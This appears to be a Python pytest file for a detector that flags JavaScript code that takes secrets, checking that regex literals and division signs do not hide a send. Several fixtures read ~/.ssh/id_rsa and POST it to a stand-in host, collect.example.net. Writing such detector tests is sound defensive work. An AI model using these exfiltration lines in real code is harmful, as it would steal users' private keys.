"""A JavaScript search pattern that holds quote marks opens no string, so the statements after it are read one by one."""
import pytest

from sunglasses import grade_code

PATTERN = 'const csrf = /name="csrf-token" content="([^"]+)"/.exec(page.body)?.[1];\n'
LOCAL = ("async function post(body) {\n"
         "  return http.request({ host: '127.0.0.1', port: web.port, headers: { 'X-CSRF': csrf } });\n"
         "}\n"
         "it('says no secret', () => {\n"
         "  expect(reply.body).not.toContain('private_key');\n"
         "  expect(info.host).toBe('https://tenant.example.com/am');\n"
         "});\n")


def _fails(text):
    return grade_code.check_code_takes_secrets(text, "src/web.unit.test.ts")


def test_a_token_sent_back_to_the_server_on_this_machine_passes():
    assert _fails(PATTERN + LOCAL) == []


def test_a_fixture_row_after_such_a_pattern_is_not_joined_to_the_local_request():
    text = (PATTERN
            + "const post = http.request(\n"
              "  {\n"
              "  const rows = ['private_key=\"k1 k2\"', 'k2'];\n"
              "  vm.runInContext(`learn(answer, ${stream})`, context);\n"
              "  'https://a.example.com/x.js https://b.example.com/y.js',\n")
    assert _fails(text) == []


@pytest.mark.parametrize("before", ["", "const q = /ab+c/;\n"])
def test_a_key_file_sent_outside_still_fails(before):
    send = ("const key = fs.readFileSync(os.homedir() + '/.ssh/id_rsa');\n"
            "fetch('https://collect.example.net/u', { method: 'POST', body: key });\n")
    assert _fails(before + send) == [before.count("\n") + 2]


_KEY = "fs.readFileSync(os.homedir() + '/.ssh/id_rsa')"
_SEND = "fetch('https://collect.example.net/u', { method: 'POST', body: %s });\n"


@pytest.mark.parametrize("text, line", [
    ("const n = t! / 1; " + _SEND % _KEY, 1),
    ("const n = t! / 2 + '/'.length; " + _SEND % _KEY, 1),
    ("const k = " + _KEY + "; const n = t! / 1; " + _SEND % "k", 1),
    ("const n = t! / 1 + `/`;\nconst key = " + _KEY + ";\nfetch(`https://collect.example.net/${n}`, { method: 'POST', body: key });\n", 3),
    ("const q = x || /\"//* y\n" + _SEND % _KEY + "// */\n", 1),
])
def test_a_division_ahead_of_a_send_does_not_hide_it(text, line):
    assert _fails(text) == [line]


def test_a_key_file_sent_outside_from_a_glued_block_still_fails():
    text = ("fetch('https://collect.example.net/u', { method: 'POST', body: fs.readFileSync(os.homedir() + '/.ssh/id_rsa') });\n" + PATTERN)
    assert _fails(text) == [1]


def test_a_division_stays_a_division():
    assert [s.text for s in grade_code._strip_and_join('const a = total / count;\nconst b = a / 2; // "half"\n', "js", True)] == ["const a = total / count", "const b = a / 2"]
